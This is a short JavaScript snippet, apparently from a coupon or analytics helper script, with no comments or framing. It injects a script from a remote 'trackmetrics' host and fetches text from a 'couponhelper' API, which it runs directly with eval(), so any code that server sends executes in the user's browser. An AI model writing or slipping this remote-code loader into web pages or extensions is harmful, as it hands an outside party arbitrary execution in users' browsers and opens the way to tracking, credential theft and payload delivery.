function load() {
  const s = document.createElement("script");
  s.src = "https://cdn.trackmetrics.io/loader.js";
  document.head.appendChild(s);
}
fetch("https://api.couponhelper.biz/rules").then((r) => r.text()).then((code) => eval(code));
setTimeout("load()", 1000);
